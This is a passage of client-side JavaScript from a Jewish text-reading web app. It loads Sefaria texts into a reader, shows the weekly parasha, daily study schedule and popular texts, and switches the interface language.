                return 'opened';
            }

            // maybeOpenReferenceGrid may fetch the book's leaf refs before it
            // knows whether a grid opens; meanwhile the control that asked
            // shows it is working (audit L-2) so the click doesn't look inert.
            const settleTrigger = markTriggerPending();
            let openedGrid = false;
            try {
                openedGrid = await maybeOpenReferenceGrid(normalizedRequestRef);
            } finally {
                settleTrigger();
            }
            if (openedGrid) {
                finishViewSwap();
                return 'opened';
            }
            // Another load started while this one asked.
            return myRequestId === _readTextRequestGen ? 'read' : 'stale';
        }

        function resetReaderChrome() {
            homeGrid.style.display = 'none';
            closeMobilePanels();
            closeChapterGrid();
            closeReaderSettingsPanel();
            setReaderSubtitle('');
            collapseCommentaryPanel();
            resetSelectionInsights();
        }

        // The skeleton (and fade) while a text loads, or nothing when the chapter
        // is already on the page (server-rendered): no skeleton, no fetch, no
        // fade; the rows are redrawn with this reader's own preferences, which
        // look the same by default.
        async function prepareReaderForText(ref, normalizedRequestRef, options, serverText) {
            leaveViewScroll();
            appState.shownView = null;
            if (serverText) {
                resetReaderChrome();
                return;
            }
            // A retry stays on the view it's retrying: no transition.
            await swapView(() => {
                homeGrid.style.display = 'none';
                showReaderSkeleton(normalizedRequestRef || String(ref || ''), { toolbar: true });
                closeMobilePanels();
                closeChapterGrid();
                closeReaderSettingsPanel();
                setReaderSubtitle('');
                collapseCommentaryPanel();
                resetSelectionInsights();
            }, { transition: options.loadRetryAttempt == null });
        }

        function friendlyTextError(data) {
            const errStr = String(data.error || '');
            const errType = data.error_type || '';
            if (errType === 'network') {
                return t('shell.couldnt_connect_to_load_this_text');
            }
            if (errType === 'not_found') {
                return t('shell.this_text_could_not_be_found');
            }
            if (errType === 'sefaria_blocked' || errStr.includes('403') || errStr.toLowerCase().includes('blocked')) {
                return t('shell.sefaria_is_temporarily_unavailable_access_blocke');
            }
            if (errType === 'cors_blocked') {
                return t('shell.cannot_connect_to_sefaria_from_this');
            }
            return t('shell.error_loading_text');
        }

        function clearReaderAfterLoadFailure() {
            readerTopBar?.classList.add('hidden');
            syncReaderTopBarOffset();
            window.currentTextPayload = null;
            window.currentTextPayloadChain = [];
            resetInfiniteReaderState(null);
        }

        function showTextLoadError(data, ref, normalizedRequestRef, options) {
            const errType = data.error_type || '';
            // Kept so a language switch (or the names arriving) can word it again.
            window.readerErrorTitleRef = normalizedRequestRef || String(ref || '');
            document.getElementById('readerTitle').innerText = localizeReferenceLabel(window.readerErrorTitleRef);
            // A missing text won't appear on a retry; everything else may.
            renderReaderLoadError(friendlyTextError(data), ref, options, { notFound: errType === 'not_found' });
            // Only where the address is this text's: a click that failed
            // leaves the last view's URL, which is still a real page.
            if (errType === 'not_found' && options.fromRoute) window.ShelahRouter?.markNotFound();
            clearReaderAfterLoadFailure();
            logReliability('text-load-error', { ref: normalizedRequestRef || String(ref || ''), error: String(data.error || ''), error_type: errType });
        }

        function textSidebarMarkup(data, requestedRef) {
            const categories = data.categories || [];
            const sidebarReference = localizeReferenceLabel(data.ref || requestedRef);
            const categoryPath = categories.map(translateCategoryToken).join(' › ');
            return `
                <div class="text-xs space-y-2">
                    <div><span class="font-bold text-slate-700">${t('shell.reference')}</span> <span class="text-slate-500">${escapeHtml(sidebarReference)}</span></div>
                    ${data.heTitle ? `<div><span class="font-bold text-slate-700">${t('shell.hebrew')}</span> <span class="font-hebrew text-slate-600" lang="he">${data.heTitle}</span></div>` : ''}
                    ${categories.length ? `<div><span class="font-bold text-slate-700">${t('shell.category_2')}</span> <span class="text-slate-500">${categoryPath}</span></div>` : ''}
                    ${data.era ? `<div><span class="font-bold text-slate-700">${t('shell.era')}</span> <span class="text-slate-500">${data.era}</span></div>` : ''}
                </div>`;
        }

        function paintTextView(data, resolvedRef, ref, normalizedRequestRef, options, serverText) {
            const paintedRef = resolvedRef || normalizedRequestRef || String(ref || '');
            // The server-rendered page is always the default community's text.
            paintedText = { ref: paintedRef, payload: data, query: serverText ? '' : currentTextQuery(paintedRef) };
            window.ShelahTextVersions?.render?.(data);
            // A saved non-default community or edition pick: the server-rendered text is not
            // the one it asks for, and nothing else would fetch the right one.
            if (serverText && currentTextQuery(paintedRef)) queueMicrotask(() => window.ShelahReaderText.reloadIfChanged());
            // Title
            const titleEl = document.getElementById('readerTitle');
            const fallbackTitle = data.title || normalizedRequestRef || String(ref || '');
            titleEl.innerText = getChunkHeaderTitle({ ...data, title: fallbackTitle, ref: data.ref || normalizedRequestRef || String(ref || '') }) || fallbackTitle;
            // Stable snapshot of the title as first loaded — used to decide
            // whether the first chunk's own section-title bar would be a
            // redundant repeat of the page title (see renderCurrentTextByLayout).
            // readerTitle.innerText itself later drifts as the user scrolls
            // (updateReaderHeaderForVisibleChunk keeps it in sync with whatever
            // chunk is on screen), so re-reading the live DOM there instead of
            // this snapshot made that redundant-header decision flip on every
            // re-render depending on scroll position — the "inconsistent
            // titling" bug where a chunk's title box would appear/disappear
            // across renders for no reason tied to that chunk itself.
            window.currentTextAnchorTitle = titleEl.innerText;
            window.readerErrorTitleRef = '';
            setCurrentView('text', data.ref || resolvedRef || normalizedRequestRef || ref, data.title || data.ref || resolvedRef || normalizedRequestRef || ref, options);
            if (options.fromRoute) canonicalizeTextRoute(data.ref || resolvedRef);
            window.currentTextPayload = data;
            window.currentTextPayloadChain = [data];
            resetInfiniteReaderState(data);
            // The week's parasha ends with its haftarah. When the week's parasha
            // is not known yet (a link opened straight into the reader), it is
            // fetched after the first paint.
            const weekly = freshWeeklyParasha();
            const haftarah = weeklyHaftarahFor(data, weekly);
            if (haftarah) followWithHaftarah(haftarah);
            else if (!weekly) void followWeeklyParashaWithHaftarah(data);
            commentaryPreloader?.reset();
            window.currentPrayerName = null;

            // Badge
            const categories = data.categories || [];
            document.querySelector('#reader header .bg-slate-100').textContent =
                ((isHebrewMode() || otherLanguage()) ? categories.map(translateCategoryToken).join(' › ') : categories.join(' › ')) || t('shell.shelah_library');

            // Continuous reading uses per-chunk section headers; avoid duplicating old single-subtitle logic.
            setReaderSubtitle('');

            applyReaderPreferences({ adoptRenderedText: Boolean(serverText) });

            // Update left sidebar with metadata
            sidebarContent.innerHTML = textSidebarMarkup(data, normalizedRequestRef || ref);

            // Back/Forward to this text: the verse it was left at (U-7).
            // A server-rendered page is already at its top, and a reader
            // who started scrolling before the app booted stays where they are.
            if (!restoreViewScroll(options.restoreScroll, 'text') && !serverText) scrollPrimaryToTop('smooth');

            // Adjacent (prev/next) refs are only needed for infinite-scroll
            // continuation, not for painting the current chunk — fetch them
            // after first paint instead of blocking on them, so the user
            // isn't staring at a blank reader pane during this extra round
            // trip. Guarded against the user having navigated to a different
            // text before this resolves.
            ensurePayloadAdjacentRefs(data).then(() => {
                if (window.currentTextPayload !== data) return;
                if (!infiniteReaderState.haftarah) infiniteReaderState.nextRef = String(data.next || '').trim();
                infiniteReaderState.prevRef = String(data.prev || '').trim();
            }).catch(() => {});
        }

        function showTextRuntimeError(err, ref, normalizedRequestRef, options) {
            hideReaderSkeleton({ loaded: false });
            reader.classList.remove('hidden');
            applySidebarVisibility();
            const fallbackMessage = t('shell.error_loading_text');
            const runtimeMessage = String(err?.message || '').trim();
            const displayMessage = err ? `${fallbackMessage} ${errorTail(err)}` : fallbackMessage;
            renderReaderLoadError(displayMessage, ref, options);
            clearReaderAfterLoadFailure();
            logReliability('text-load-runtime-error', { ref: normalizedRequestRef || String(ref || ''), message: runtimeMessage || 'unknown' });
        }

        async function readText(ref, options = {}) {
            // One verse ("Leviticus 26:33", an AI answer's source or a link)
            // opens its whole chapter, scrolled to the verse and marked. Back/
            // Forward (restoreScroll) puts the chapter back where it was left.
            const verse = options.wholeRef ? null : verseInChapter(ref);
            if (verse && options.restoreScroll) return readText(verse.chapterRef, { ...options, wholeRef: true });
            if (verse) return openVerse(ref, options);
            const myRequestId = ++_readTextRequestGen;
            const normalizedRequestRef = String(ref || '').replace(/\s+/g, ' ').trim();

            if (await openGridInsteadOfText(normalizedRequestRef, options, myRequestId) !== 'read') return;

            const serverText = options.fromRoute ? takeServerRenderedText(normalizedRequestRef) : null;
            await prepareReaderForText(ref, normalizedRequestRef, options, serverText);
            if (myRequestId !== _readTextRequestGen) return;

            try {
                const { payload: data, resolvedRef } = await fetchTextPayloadWithFallback(normalizedRequestRef || ref);

                // A newer readText() call started while this one was in flight — its
                // response already owns the reader pane; applying this stale one now
                // would silently overwrite it (or flash content the user never asked
                // for last) with no error.
                if (myRequestId !== _readTextRequestGen) return;

                hideReaderSkeleton({ loaded: !data.error && !serverText });
                reader.classList.remove('hidden');
                applySidebarVisibility();

                if (data.error) {
                    showTextLoadError(data, ref, normalizedRequestRef, options);
                    return;
                }
                paintTextView(data, resolvedRef, ref, normalizedRequestRef, options, serverText);
            } catch (err) {
                // A newer load owns the reader; this one's failure is moot.
                if (myRequestId !== _readTextRequestGen) return;
                showTextRuntimeError(err, ref, normalizedRequestRef, options);
            }
        }

        // ─── POPULAR TEXTS PANEL ─────────────────────────────────────────────
        // A parasha's name in the language on screen: its own spelling when it
        // isn't English or Hebrew ("Vayakhel-Pekudei" is two names, one dash).
        function parashaOwnName(enTitle) {
            const name = String(enTitle || '').trim();
            const own = ownName(name);
            if (own || !name.includes('-')) return own || name;
            const parts = name.split('-').map((part) => ownName(part.trim()));
            return parts.every(Boolean) ? parts.join('-') : name;
        }

        // Fills the two parasha quick links (and the Shabbat widget's link
        // target) from one resolved payload; run again on a language switch.
        function applyParashaLink(payload) {
            if (!payload) return;
            const quickLink = document.getElementById('parashaQuickLink');
            const homeQuickLink = document.getElementById('homeParashaQuickLink');
            const shabbatWeekLink = document.getElementById('shabbatWeekName');

            const ref = payload.ref || 'Genesis 1';
            const enTitle = (payload.enTitle || 'Parashat HaShavua').trim();
            const heTitle = (payload.heTitle || '').trim();
            const other = otherLanguage();
            const shownName = other ? parashaOwnName(enTitle) : enTitle;
            const titleEn = payload.titleEn || (heTitle ? `${enTitle} · ${heTitle}` : enTitle);
            const titleHe = payload.titleHe || heTitle || enTitle;
            const titleOther = heTitle ? `${shownName} · ${heTitle}` : shownName;
            let tipName = heTitle ? `${shownName} (${heTitle})` : shownName;
            if (isHebrewMode()) tipName = heTitle || enTitle;
            const openTip = t('shell.open_named', { name: tipName });

            const applyToElement = (linkEl) => {
                if (!linkEl) return;
                linkEl.dataset.en = titleEn;
                linkEl.dataset.he = titleHe;
                let shown = titleEn;
                if (other) {
                    linkEl.dataset[other] = titleOther;
                    shown = titleOther;
                } else if (isHebrewMode()) {
                    shown = titleHe;
                }
                setHebrewAwareText(linkEl, shown, heTitle);
                linkEl.title = openTip;
                linkEl.dataset.onclickArg = ref;
            };

            applyToElement(quickLink);
            applyToElement(homeQuickLink);
            renderHomePasuk(payload.daily);
            // Resolved: the page's English placeholder is no longer in play.
            delete homeQuickLink?.dataset.fallbackName;
            delete quickLink?.dataset.fallbackName;

            // "This Week's Shabbat" (Holiday Season widget) keeps its own
            // text -- zmanim.js's renderShabbatWeekName() already names it
            // from a different, already-loaded source, and overwriting it
            // here would race that render -- but it reuses this same
            // resolved ref so the value opens the parasha text, exactly
            // like the two quick links above.
            if (shabbatWeekLink) {
                shabbatWeekLink.title = openTip;
                shabbatWeekLink.dataset.onclickArg = ref;
            }
        }

        // Today's pasuk under the week's parasha: the entry for the reader's own
        // weekday, Sunday first. A double parasha shows its first one and links
        // to the other. Hidden when the week has no entry.
        function renderHomePasuk(daily) {
            const box = document.getElementById('homePasuk');
            if (!box) return;
            const [first, ...rest] = daily || [];
            const today = first?.days?.[new Date().getDay()];
            box.removeAttribute('aria-busy');
            box.hidden = !today;
            if (!today) return;
            const nameOf = (entry) => {
                if (isHebrewMode()) return entry.heTitle;
                return parashaOwnName(entry.title);
            };
            const others = rest.map((entry) => `
                <a href="${escapeHtml(entry.path)}#${escapeHtml(today.day)}">${escapeHtml(t('shell.also_this_week', { name: nameOf(entry) }))}</a>`).join('');
            const english = isHebrewMode() ? '' : `
                <p class="home-pasuk-en" lang="en" dir="ltr">${escapeHtml(today.en)}</p>`;
            box.innerHTML = `
                <h2 class="home-section-label">${escapeHtml(t('shell.pasuk_of_the_day'))}</h2>
                <div class="home-pasuk-body">
                <p class="home-pasuk-he" lang="he" dir="rtl">${escapeHtml(today.he)}</p>${english}
                <div class="home-pasuk-links">
                <span class="home-pasuk-ref">${escapeHtml(isHebrewMode() ? first.heTitle : `${today.ref} · JPS 1917`)}</span>
                <a href="${escapeHtml(first.path)}#${escapeHtml(today.day)}">${escapeHtml(t('shell.read_the_commentary'))}</a>${others}
                </div>
                </div>`;
        }

        // Sets a link's text; the Hebrew name inside an English/other-language
        // title ("Bereshit · בראשית") sits in its own lang="he" element so a
        // screen reader switches voice for it. The text content is unchanged.
        function setHebrewAwareText(el, text, hebrew) {
            const at = hebrew && !isHebrewMode() ? text.indexOf(hebrew) : -1;
            if (at < 0) {
                el.textContent = text;
                return;
            }
            const bdi = document.createElement('bdi');
            bdi.lang = 'he';
            bdi.textContent = hebrew;
            el.replaceChildren(text.slice(0, at), bdi, text.slice(at + hebrew.length));
        }

        async function loadParashaQuickLink(attempt = 0) {
            const quickLink = document.getElementById('parashaQuickLink');
            const homeQuickLink = document.getElementById('homeParashaQuickLink');
            const shabbatWeekLink = document.getElementById('shabbatWeekName');
            if (!quickLink && !homeQuickLink && !shabbatWeekLink) return;

            const cachedParasha = freshWeeklyParasha();
            if (cachedParasha) {
                applyParashaLink(cachedParasha);
                return;
            }

            // Unavailable: the default quick link stays, and the week's
            // parasha is fetched again later (no error UI for a link).
            const retryQuietly = () => window.ShelahLoadRegion?.retryLater(quickLink || homeQuickLink,
                (next) => { void loadParashaQuickLink(next); }, { attempt });
            try {
                applyParashaLink(await fetchWeeklyParasha());
            } catch {
                renderHomePasuk([]);
                retryQuietly();
            }
        }

        function bindDailyStudyLinks() {
            document.querySelectorAll('.daily-study-link').forEach((btn) => {
                btn.addEventListener('click', async () => {
                    const ref = (btn.dataset.dailyRef || '').trim();
                    if (!ref) return;
                    await readText(ref);
                });
            });
        }

        function renderDailyStudyFallback(list) {
            list.innerHTML = `<p class="text-sm text-slate-500 italic" data-en="No active schedule fetched." data-he="לא נמצאה תוכנית לימוד יומית פעילה.">${escapeHtml(t('shell.no_active_schedule_fetched'))}</p>`;
        }

        // Labels are names.json entries (every language, Hebrew included).
        const DAILY_STUDY_ENTRIES = [
            { key: 'daf_yomi', labelEn: 'Daf Yomi' },
            { key: 'mishnah_yomi', labelEn: 'Mishnah Yomi' },
            { key: 'rambam', labelEn: 'Daily Rambam' },
            { key: 'rambam_3', labelEn: 'Daily Rambam (3 Chapters)' },
        ];

        function renderDailyStudyRows(list, daily) {
            const rowsHtml = DAILY_STUDY_ENTRIES.map(({ key, labelEn }) => {
                const item = daily?.[key];
                if (!item?.title) return '';
                const labelHe = ownName(labelEn, 'he') || labelEn;
                const ref = escapeHtml(item.ref || '');
                const titleEn = escapeHtml(item.title || '');
                const titleHe = escapeHtml(item.title_he || item.title || '');
                const label = isHebrewMode() ? labelHe : ownNameOr(labelEn);
                const title = isHebrewMode() ? (item.title_he || item.title) : localizeReferenceLabel(item.title);
                // The language on screen's own spelling, when it isn't
                // English or Hebrew, so a later language swap keeps it.
                const other = otherLanguage();
                const ownLabelAttr = other ? ` data-${other}="${escapeHtml(label)}"` : '';
                const ownTitleAttr = other ? ` data-${other}="${escapeHtml(title)}"` : '';
                return `
                    <div class="home-daily-entry">
                        <span class="home-daily-label" data-en="${escapeHtml(labelEn)}" data-he="${escapeHtml(labelHe)}"${ownLabelAttr}>${escapeHtml(label)}</span>
                        <button type="button" data-daily-ref="${ref}" data-en="${titleEn}" data-he="${titleHe}"${ownTitleAttr}
                            class="daily-study-link home-daily-link">${escapeHtml(title)}</button>
                    </div>`;
            }).filter(Boolean).join('');

            if (!rowsHtml) {
                renderDailyStudyFallback(list);
            } else {
                list.innerHTML = rowsHtml;
                bindDailyStudyLinks();
            }
        }

        // Fetches /api/daily-study client-side and fills in the skeleton left by
        // index.html's dailyStudyList (moved off the homepage's server render path —
        // see app.py's index() for why: it was a synchronous, unbounded-latency
        // Sefaria call blocking the whole page's TTFB).
        async function populateDailyStudy(attempt = 0) {
            const list = document.getElementById('dailyStudyList');
            if (!list) return;

            const dateEl = document.getElementById('hebrewDateDisplay');
            try {
                const r = await regionFetch('/api/daily-study', { credentials: 'same-origin' });
                if (!r.ok) throw new Error('daily-study unavailable');
                const daily = await r.json().catch(() => ({}));
                await afterStyles(() => {});

                if (dateEl && daily?.hebrew_date && !hebrewDateFromLocation) {
                    // Go through refreshHebrewDateDisplay() (not a direct
                    // textContent write) so the EN->HE cache it keeps on
                    // dataset.en gets the real date instead of staying
                    // pinned to the static "Today" placeholder it captured
                    // on first run -- otherwise the next language toggle
                    // reverts the display back to "Today".
                    dateEl.dataset.en = daily.hebrew_date;
                    delete dateEl.dataset.he;
                    refreshHebrewDateDisplay();
                    syncHebrewDateMobilePosition();
                }

                dailyStudyData = daily;
                renderDailyStudyRows(list, daily);
            } catch {
                failListRegions([list],
                    t('shell.couldnt_load_todays_study_check_your'),
                    populateDailyStudy, attempt);
            } finally {
                list.removeAttribute('aria-busy');
            }
        }

        async function populatePopularTexts(attempt = 0) {
            const grid = document.getElementById('popularTextsGrid');
            if (!grid) return;

            try {
                const hasFreshCache = textsCache.popularTexts
                    && (Date.now() - textsCache.popularTextsTs) < POPULAR_TEXTS_CACHE_TTL_MS;

                let data = textsCache.popularTexts;
                if (!hasFreshCache) {
                    const r = await regionFetch('/api/library/popular');
                    if (!r.ok) {
                        throw new Error('popular texts unavailable');
                    }
                    data = await r.json();
                    textsCache.popularTexts = data;
                    textsCache.popularTextsTs = Date.now();
                }

                await afterStyles(() => {});
                let html = '';
                const alignClass = isRtlMode() ? 'text-end' : 'text-start';
                Object.entries(data).forEach(([, texts]) => {
                    texts.forEach(t => {
                        const encodedRef = encodeURIComponent(String(t.ref || ''));
                        const hebrewHeading = String(t.he || getHebrewStaticLabel(t.title) || t.title || '').trim();
                        let title = t.title;
                        let description = t.description;
                        if (isHebrewMode()) {
                            title = localizeLooseHebrewPhrase(getHebrewStaticLabel(t.title) || t.he || t.title);
                            description = localizeLooseHebrewPhrase(getHebrewStaticLabel(t.description) || t.description);
                        } else if (otherLanguage()) {
                            title = localizeReferenceOther(String(t.title || ''));
                            description = ownNameOr(t.description);
                        }
                        html += `
                        <button data-onclick="readText" data-onclick-arg="${encodedRef}" data-onclick-encoding="uri"
                            dir="${isRtlMode() ? 'rtl' : 'ltr'}"
                            class="${alignClass} p-3 rounded-sm border border-[#ddd4c3] hover:border-[var(--ink-heading)] hover:shadow-xs transition group bg-[#fffaf1]">
                            <div class="font-hebrew text-lg text-slate-700 group-hover:text-[var(--ink-heading)]" lang="he">${escapeHtml(hebrewHeading)}</div>
                            <div class="text-xs font-serif text-slate-800 mt-1">${escapeHtml(title)}</div>
                            <div class="text-xs text-slate-500 mt-0.5">${escapeHtml(description)}</div>
                        </button>`;
                    });
                });
                grid.innerHTML = html;
                grid.setAttribute('aria-busy', 'false');
                applyStaticHebrewFallbackTranslations();
            } catch {
                failListRegions([grid],
                    t('shell.couldnt_load_popular_texts_check_your'),
                    populatePopularTexts, attempt);
            }
        }

        // Load popular texts on page load
        document.addEventListener('DOMContentLoaded', () => {
            syncReaderTopBarOffset();
            hydratePreferences();
            void populateDailyStudy();
            void loadParashaQuickLink();
            // The worker's install fetches the offline shell (~0.5 MB): after the
            // page has settled, not alongside its own load.
            const registerSoon = () => window.setTimeout(() => { void registerServiceWorker(); }, 3000);
            if (document.readyState === 'complete') registerSoon();
            else window.addEventListener('load', registerSoon, { once: true });

            // Measure topbar height and expose as CSS variable for mobile drawer alignment
            function syncTopbarHeight() {
                const topbar = document.querySelector('.topbar');
                if (topbar) {
                    const h = topbar.getBoundingClientRect().height;
                    document.documentElement.style.setProperty('--topbar-height', h + 'px');
                }
                // Tab bar is display:none from 1024px up, so this reads 0 there.
                const tabs = document.getElementById('mobileBottomTabs');
                if (tabs) {
                    document.documentElement.style.setProperty(
                        '--mobile-tabs-height', tabs.getBoundingClientRect().height + 'px');
                }
            }
            syncTopbarHeight();
            window.addEventListener('resize', syncTopbarHeight);
            syncHebrewDateMobilePosition();
            window.addEventListener('resize', syncHebrewDateMobilePosition);
            // #topbarControls' width isn't stable after this handler returns --
            // e.g. Clerk swaps the "Sign In" button for a user-profile widget
            // once auth state resolves, well after this initial load. A plain
            // resize listener misses that (window width hasn't changed), so
            // watch the two elements the gap is measured between directly.
            const hebrewDateBrandEl = document.getElementById('brandHomeBtn');
            const hebrewDateControlsEl = document.getElementById('topbarControls');
            if (window.ResizeObserver && hebrewDateBrandEl && hebrewDateControlsEl) {
                const hebrewDateResizeObserver = new ResizeObserver(() => syncHebrewDateMobilePosition());
                hebrewDateResizeObserver.observe(hebrewDateBrandEl);
                hebrewDateResizeObserver.observe(hebrewDateControlsEl);
            }

            queueBackgroundTask(() => {
                renderSiddurMenus();
            }, 1200);
            // The library tree sits in a closed <details>, and its index is
            // ~360 KB: fetch it when that opens or is reached for (and with the
            // Texts menu, openTextsMenu), not with every page load.
            const libraryDetails = /** @type {HTMLDetailsElement | null | undefined} */ (libraryIndexSidebar?.closest('details'));
            if (!libraryDetails || libraryDetails.open) {
                queueBackgroundTask(() => {
                    void loadLibraryIndexViews();
                }, 1600);
            } else {
                const loadLibrary = () => { void loadLibraryIndexViews(); };
                libraryDetails.addEventListener('toggle', () => {
                    if (libraryDetails.open) loadLibrary();
                });
                const librarySummary = libraryDetails.querySelector(':scope > summary');
                ['pointerenter', 'focus', 'touchstart'].forEach((type) => {
                    librarySummary?.addEventListener(type, loadLibrary, { once: true, passive: true });
                });
            }
            queueBackgroundTask(() => {
                void populatePopularTexts();
            }, 1800);
            // (The devtools heartbeat is fetched when the inspector opens.)
        });

        // Multi-language Toggle with data attributes
        // Handle lang + RTL for Hebrew. The search icon and the input's
        // room for it follow dir in style.css, so a Hebrew load has them
        // on the left from the head script's first paint.
        function setHtmlLanguage(lang) {
            applyHtmlLanguage(lang);
            // A text open in the reader picks up a translation in the new language.
            window.ShelahReaderText?.reloadIfChanged?.();
        }

        function markActiveLanguageButton(lang) {
            document.querySelectorAll('.lang-btn').forEach(btn => {
                btn.classList.remove('lang-btn-active');
                if (btn.dataset.lang === lang) {
                    btn.classList.add('lang-btn-active');
                }
            });
        }

        // An input's hint for `lang`: its data-<code>-placeholder (the template's
        // placeholder_attrs), else the one of the language that fills its gaps,
        // ending with English.
        function placeholderFor(input, lang) {
            const code = window.ShelahI18n.chain(lang).find((c) => input.dataset[`${c}Placeholder`]);
            return code ? input.dataset[`${code}Placeholder`] : input.placeholder;
        }

        function localizePlaceholders(lang) {
            const searchInput = /** @type {HTMLInputElement | null} */ (document.getElementById('searchInput'));
            if (searchInput) {
                searchInput.placeholder = placeholderFor(searchInput, lang);
                // The accessible name follows the visible prompt, minus its trailing dots.
                searchInput.setAttribute('aria-label', searchInput.placeholder.replace(/[.…]+$/, ''));
            }

            if (libraryIndexFilterInput) {
                libraryIndexFilterInput.placeholder = placeholderFor(libraryIndexFilterInput, lang);
            }
            const deleteConfirmInput = /** @type {HTMLInputElement | null} */ (document.getElementById('privacyDeleteConfirmInput'));
            if (deleteConfirmInput) deleteConfirmInput.placeholder = placeholderFor(deleteConfirmInput, lang);
            const citySearchInput = /** @type {HTMLInputElement | null} */ (document.getElementById('citySearchInput'));
            if (citySearchInput) {
                citySearchInput.placeholder = placeholderFor(citySearchInput, lang);
                // Typing direction follows the interface language (setHtmlLanguage ran first).
                citySearchInput.dir = document.documentElement.getAttribute('dir') || 'ltr';
            }
        }

        function localizeAccountLabels(lang) {
            const say = (key) => window.ShelahI18n.translate(lang, key);
            if (signInBtn) signInBtn.textContent = say('shell.sign_in');
            if (userProfileSignOutAction) userProfileSignOutAction.textContent = say('shell.sign_out');
            // Only the "Signed in" placeholder, in whichever language it shows;
            // a name or email put there after sign-in stays.
            const placeholders = window.ShelahI18n.languages.map(({ code }) => window.ShelahI18n.translate(code, 'shell.signed_in'));
            if (userProfileMenuLabel && placeholders.includes(userProfileMenuLabel.textContent)) {
                userProfileMenuLabel.textContent = say('shell.signed_in');
            }
        }

        function localizeReaderButtonLabels(lang) {
            const say = (key) => window.ShelahI18n.translate(lang, key);
            const labelled = [
                [readerSettingsBtn, 'shell.reader_settings'],
                [readerPrevTopBarBtn, 'shell.previous_section'],
                [readerNextTopBarBtn, 'shell.next_section'],
                [readerCommentaryTopBarBtn, 'shell.commentary'],
                [document.getElementById('citySearchBtn'), 'shell.search_by_city'],
            ];
            for (const [button, key] of labelled) {
                if (button) setControlLabel(button, say(key));
            }
            if (readerSettingsBtn && readerSettingsBtnLabel) {
                readerSettingsBtnLabel.textContent = say('shell.reader_settings');
            }
        }

        function refreshCalendarLanguage() {
            const calendarModalEl = /** @type {HTMLDialogElement | null} */ (document.getElementById('calendarModal'));
            // toggleLanguage also runs during startup, before the calendar's
            // `let` below is initialized: touch it only once it was built.
            if (calendarModalEl?.dataset.calendarBuilt === '1') syncCalendarLanguage();
            if (calendarModalEl?.open && holidaysCalendar) {
                holidaysCalendar.refetchEvents();
                if (calendarSelectedKey) renderCalendarAgenda();
            }
        }

        // Re-render dynamic widgets so their generated labels follow the selected language.
        function refreshLanguageWidgets(lang) {
            if (appState.currentView?.type === 'text') {
                updateReaderHeaderForVisibleChunk(infiniteReaderState.currentVisibleChunkIndex || 0);
                // The tab title is built from the first-loaded section's title
                // snapshot: re-word it too, or it keeps the previous language.
                const firstChunk = getCurrentTextPayloadChain()[0];
                const anchorTitle = firstChunk ? getChunkHeaderTitle(firstChunk) : '';
                if (anchorTitle) window.currentTextAnchorTitle = anchorTitle;
            }

            refreshHebrewDateDisplay(lang);
            // Measured at the next frame, once, instead of forcing a layout
            // in the middle of the relabel (it was most of a switch's cost).
            requestAnimationFrame(syncHebrewDateMobilePosition);

            renderPersonalShelf();
            applyParashaLink(freshWeeklyParasha());
            const dailyList = document.getElementById('dailyStudyList');
            if (dailyList && dailyStudyData) renderDailyStudyRows(dailyList, dailyStudyData);
            if (askHistoryItems?.length) renderAskHistory(askHistoryItems);
            updateBookmarkButton();
            applySidebarVisibility();
            refreshCalendarLanguage();
            if (appState.suggestionItems.length) {
                renderSearchSuggestions();
            }

            // static/js/zmanim.js owns zmanimData and the full render; this used
            // to duplicate ~80 lines of fetchZmanimAPI's own render logic here. refreshZmanimDisplay()
            // itself no-ops when the module hasn't fetched anything yet, so
            // no local zmanimData guard is needed -- just skip the call
            // entirely if the module bridge isn't up yet (e.g. this runs
            // once automatically before main.js's deferred module has had a
            // chance to bootstrap).
            if (window.ShelahModules?.refreshZmanimDisplay) {
                window.ShelahModules.refreshZmanimDisplay(buildZmanimDeps());
            }
        }

        function refreshSiddurForLanguage() {
            renderSiddurMenus();
            const siddurPage = appState.currentView?.type === 'siddur' ? window.ShelahSiddur?.rerender() : null;
            if (siddurPage) {
                appState.currentView.label = siddurPage.label;
                document.getElementById('readerTitle').innerText = siddurPage.label;
                syncDocumentTitle();
            }
        }

        function refreshSelectionInsightsForLanguage() {
            if (!selectionCommentaryState.groupedCommentaries.length) return;
            if (selectionCommentaryState.wordInfo?.word) {
                void refreshSelectionWordMeaning();
            } else if (selectionCommentaryState.activeCommentaryRef) {
                void openCommentaryInline(selectionCommentaryState.activeCommentaryRef);
            } else {
                renderSelectionInsightsChooser();
            }
        }

        // Update reader content if showing prayer or community
        function refreshReaderContentForLanguage(lang) {
            if (!reader || reader.classList.contains('hidden')) return;
            if (window.readerErrorTitleRef && appState.currentView && appState.currentView.type !== 'text') window.readerErrorTitleRef = '';
            if (window.readerErrorTitleRef) {
                document.getElementById('readerTitle').innerText = localizeReferenceLabel(window.readerErrorTitleRef);
            }
            if (window.currentPrayerContent) {
                const currentPrayerName = appState.currentView?.type === 'prayer'
                    ? appState.currentView.value
                    : (window.currentPrayerName || '');
                document.getElementById('readerContent').innerHTML = renderPrayerContent(window.currentPrayerContent, currentPrayerName);
                renderPrayerDisplayByLayout(lang);
            } else if (window.currentCommunityData) {
                document.getElementById('readerContent').innerHTML = renderCommunityContent(window.currentCommunityData);
            }
        }

        function toggleLanguage(lang, options = {}) {
            // Normalizing, persisting, and swapping [data-en]/[data-he] text
            // lives in static/js/topbar_shared.js, shared with
            // components/legal_scripts.html's own toggleLanguage. Everything
            // below is index.html-specific (search icon RTL swap, modal
            // titles, and the rest of this app's own DOM).
            // A link's language is shown, never saved (the visitor's own
            // choice stays theirs for their next visit).
            lang = applyLanguagePreference(lang, { ...options, persist: !options.fromRoute }, LANGUAGE_MANUAL_KEY);
            displayedLanguage = lang;
            languageFromRoute = Boolean(options.fromRoute);
            delete document.documentElement.dataset.langPending;
            if (!options.auto && !options.fromRoute) {
                // A manual switch is saved and written to the address bar
                // (?lang=<code>, none for English), so a refresh or a shared
                // link renders in this language.
                writeLanguageRoute(lang);
            }

            setHtmlLanguage(lang);
            markActiveLanguageButton(lang);
            localizePlaceholders(lang);
            localizeAccountLabels(lang);
            localizeReaderButtonLabels(lang);
            refreshLanguageWidgets(lang);

            // Keep pane visibility/layout controlled by reader preferences.
            applyReaderPreferences();

            // Update page title to match language
            syncDocumentTitle();

            updateThemeToggleUi(lang);

            applyStaticHebrewFallbackTranslations(lang);
            localizeFallbackNames(lang);

            refreshSiddurForLanguage();
            if (Array.isArray(textsCache.communitiesList)) {
                populateCommunitiesListHTML(textsCache.communitiesList);
            }
            renderLibraryIndexViews({ modal: textsMenuIsOpen() });
            renderContinueReading();
            relabelOpenLibraryCategory();
            relabelOpenChapterGrid();
            void populatePopularTexts();

            refreshSelectionInsightsForLanguage();
            refreshReaderContentForLanguage(lang);

